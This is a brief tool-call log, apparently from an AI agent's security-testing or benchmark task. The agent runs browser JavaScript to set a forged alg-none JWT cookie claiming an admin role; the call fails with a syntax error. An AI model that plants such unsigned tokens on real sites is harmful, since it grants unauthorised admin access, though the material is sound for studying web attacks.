# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-4
- **Identifier**: browser_set_admin_cookie
- **Call ID**: 3KufwRW124d8SS9WgyHyKwpLK2V

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
js: 'document.cookie = ''token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.; Path=/''; return JSON.stringify({cookie: document.cookie, url: location.href});'
op: eval
session: ai-browser
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[error] eval failed: evaluate js: eval js error: SyntaxError: Unexpected token ';' <nil>
``````````

## STDERR

(empty)
